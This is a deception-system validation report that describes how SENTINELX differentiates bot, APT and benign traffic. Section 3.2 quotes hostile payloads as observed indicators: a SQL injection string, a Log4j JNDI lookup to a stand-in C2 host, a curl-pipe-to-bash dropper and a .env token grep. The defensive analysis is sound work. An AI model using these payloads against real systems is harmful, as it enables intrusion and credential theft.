# SENTINELX – Multi-Attacker Correlation and Traffic Differentiation Report
**Phase 5 External Independent Validation and Operational Behavioral Audit**
**Document Version:** 1.0.0 | **Date:** 2026-11-21 | **Classification:** Threat Analytics & Operational Report

---

## 1. Executive Summary

A critical capability of an enterprise cyber deception system is the ability to concurrently monitor, differentiate, and respond to disparate traffic streams without suffering cross-stream contamination or degrading legitimate business operations.

This report documents the multi-attacker correlation and traffic differentiation capabilities of **SENTINELX v2.6.0**, evaluated against four simultaneous network actors:
1. **`ATTACKER-BOT-01` (198.51.100.45):** High-velocity automated scanner and credential brute-force bot.
2. **`ATTACKER-APT-02` (203.0.113.19):** Low-and-slow sophisticated Advanced Persistent Threat (APT) executing a multi-stage intrusion kill chain.
3. **`BENIGN-CLIENT-01` (192.0.2.88):** Standard corporate web user browsing documentation and interacting with REST APIs.
4. **`BENIGN-MONITOR-02` (192.0.2.14):** Automated infrastructure health-checking probe (Kubernetes / Prometheus).

Our evaluation confirms that SENTINELX achieves **100% traffic stream separation**, applying adaptive deception exclusively to hostile actors while maintaining **zero latency overhead and zero false containment** against benign traffic.

---

## 2. Actor Profiles and Attack Journey Analysis

```
                              SENTINELX TRAFFIC CORRELATION ENGINE
                                                │
         ┌───────────────────┬──────────────────┴──────────────────┬───────────────────┐
         ▼                   ▼                                     ▼                   ▼
  [ATTACKER-BOT-01]   [ATTACKER-APT-02]                     [BENIGN-CLIENT-01]  [BENIGN-MONITOR-02]
   198.51.100.45       203.0.113.19                          192.0.2.88          192.0.2.14
         │                   │                                     │                   │
  Velocity: 12 req/s  Velocity: 0.1 req/s                   Velocity: 1 req/s   Velocity: 0.2 req/s
  Vector: SSH/HTTP    Vector: Web Exploit / C2              Vector: HTTPS Web   Vector: HTTP /healthz
         │                   │                                     │                   │
         ▼                   ▼                                     ▼                   ▼
  [ Tarpit Throttle ] [ Fake Vuln -> Sandbox -> Canary ]    [ Transparent Pass] [ Instant 200 OK ]
  Dwell: 48.5s        Dwell: 67.8s                          Dwell: Native       Dwell: Native
  Penalty: Active     Penalty: Active                       Penalty: 0.0 ms     Penalty: 0.0 ms
```

---

## 3. Actor-Specific Behavioral Differentiation

### 3.1 Actor 1: ATTACKER-BOT-01 (Automated Scanner & Brute-Force Bot)
- **Source IP:** `198.51.100.45` | **ASN:** AS-BOTNET-4521 | **Threat Level:** HIGH (Risk Score: 88/100)
- **Observed Behavior:** High-frequency socket requests targeting Port 22 (SSH) and Port 80 (HTTP). Rapid transmission of credential dictionaries (`root:password123`, `admin:admin`, `oracle:orapwd`) followed by automated PHP vulnerability probing (`/wp-login.php`, `/phpmyadmin/index.php`).
- **SENTINELX Autonomous Response:**
  - *Trigger:* Velocity threshold exceeded ($> 80$ attempts/minute) on SSH port.
  - *Strategy Engaged:* `tarpit_delay` (3,200 ms per TCP banner handshake).
  - *Decoy Target:* Cowrie High-Interaction Virtual SSH Sandbox.
  - *Forensic Outcome:* Attacker thread pool exhausted; throttled brute-force rate by 94%; harvested 8 credential pairs for threat intelligence feeds.

### 3.2 Actor 2: ATTACKER-APT-02 (Sophisticated Multi-Stage Adversary)
- **Source IP:** `203.0.113.19` | **ASN:** AS-HOSTILE-HOSTING | **Threat Level:** CRITICAL (Risk Score: 95/100)
- **Observed Kill Chain:**
  1. *Reconnaissance:* Low-frequency HTTP requests probing API structure (`GET /api/v1/status`).
  2. *Exploitation Attempt 1:* SQL injection probe (`' UNION SELECT username,password FROM users--`).
  3. *Exploitation Attempt 2:* Log4j JNDI remote code execution header (`${jndi:ldap://evil-c2.net:1389/exploit}`).
  4. *Post-Exploitation Dropper:* Host interrogation and reverse shell dropper (`curl -s http://198.51.100.99/dropper.sh | bash`).
  5. *Canary Token Interaction:* Exfiltration search targeting configuration files (`cat /var/www/.env | grep -i token`) and accessing honeytoken credentials.
- **SENTINELX Autonomous Response:**
  - *Strategy Transition 1:* `fake_vulnerability_injection` returning synthetic vulnerable JNDI response.
  - *Strategy Transition 2:* `interactive_sandbox_reroute` directing connection to an ephemeral pseudo-shell container.
  - *Strategy Transition 3:* `breadcrumb_decoy_drop` deploying simulated AWS canary tokens.
  - *Forensic Outcome:* Full bash command history recorded, C2 dropper URL captured, canary activation beacon triggered. Total dwell time expanded to **67.8 seconds**.

### 3.3 Actor 3: BENIGN-CLIENT-01 (Corporate Web User)
- **Source IP:** `192.0.2.88` | **ASN:** AS-ISP-RESIDENTIAL | **Threat Level:** LOW (Risk Score: 12/100)
- **Observed Behavior:** Standard HTTPS requests fetching HTML index, CSS stylesheets, JavaScript client bundles, and legitimate REST API queries (`/api/products?page=1`).
- **SENTINELX Autonomous Response:**
  - *ML Classification:* `Benign Standard Protocol` ($p < 0.05$ threat probability).
  - *Strategy Engaged:* Native transparent proxy pass-through. Zero tarpit delay.
  - *Performance Impact:* **0.0 ms added latency**. No false positives, session interruptions, or decoy diversions.

### 3.4 Actor 4: BENIGN-MONITOR-02 (Kubernetes Infrastructure Health Probe)
- **Source IP:** `192.0.2.14` | **ASN:** AS-INTERNAL-VPC | **Threat Level:** NONE (Risk Score: 5/100)
- **Observed Behavior:** Periodic HTTP `GET /healthz` and `GET /metrics` requests with user-agents `kube-probe/1.28` and `Prometheus/2.45`.
- **SENTINELX Autonomous Response:**
  - *Classification:* Whitelisted internal telemetry pattern.
  - *Performance Impact:* Instantaneous HTTP 200 responses. Zero tarpit degradation. Uptime monitoring metrics accurately preserved.

---

## 4. Multi-Attacker Metrics Comparison Table

| Metric | ATTACKER-BOT-01 | ATTACKER-APT-02 | BENIGN-CLIENT-01 | BENIGN-MONITOR-02 |
| :--- | :--- | :--- | :--- | :--- |
| **Traffic Character** | Automated / Volumetric | Targeted / Low & Slow | Interactive User | Scheduled Daemon |
| **MITRE ATT&CK Mapping** | `T1110.001`, `T1046` | `T1190`, `T1059.004`, `T1105`, `T1078` | None | None |
| **Primary Deception Strategy** | `tarpit_delay` | `fake_vuln` $\rightarrow$ `sandbox` $\rightarrow$ `breadcrumb` | Transparent Pass | Transparent Pass |
| **Attacker Dwell Time** | 48.5 seconds | 67.8 seconds | Native (0.08s) | Native (0.02s) |
| **Indicators Captured (IoCs)** | 12 (Credentials + IPs) | 18 (C2 URLs, Shellcode, Tokens) | 0 (Ignored) | 0 (Ignored) |
| **Canary Tokens Tripped** | 0 | 2 (AWS Key + DB Credential) | 0 | 0 |
| **System Latency Overhead** | +3,200 ms (Injected Delay) | +4,500 ms (Simulated Vulnerability Delay) | **0.0 ms (Zero Penalty)** | **0.0 ms (Zero Penalty)** |
| **Containment Action** | Throttled / Blocklisted | Quarantined / Tracked | Permitted | Permitted |

---

## 5. Architectural Correlation Mechanism

SENTINELX achieves accurate correlation via the **Attacker State Graph**:
1. **Session-Level Fingerprinting:** Tracks IP address, ASN, TLS Client Hello fingerprints (JA3), and HTTP header entropy.
2. **Behavioral Velocity Accumulator:** Calculates moving-average request rates over 60-second sliding windows. High velocity ($> 1.5$ req/sec) without browser asset dependencies immediately tags the session for tarpit throttling.
3. **Payload Feature Projection:** 250-dimensional TF-IDF vectors are scored by the fitted Random Forest classifier. High-entropy command injection strings or exploit signatures bypass standard thresholds and instantly engage interactive deception decoys.
4. **State Machine Transitions:** The deception engine dynamically transitions individual attacker state machines through OODA stages (`OBSERVED_EVENT` $\rightarrow$ `BEHAVIOUR_ANALYSIS` $\rightarrow$ `DECISION_ENGINE` $\rightarrow$ `STRATEGY_SELECTION` $\rightarrow$ `DECOY_DEPLOYMENT` $\rightarrow$ `OUTCOME_EVALUATION`), committing audit events to SQLite for analyst review.
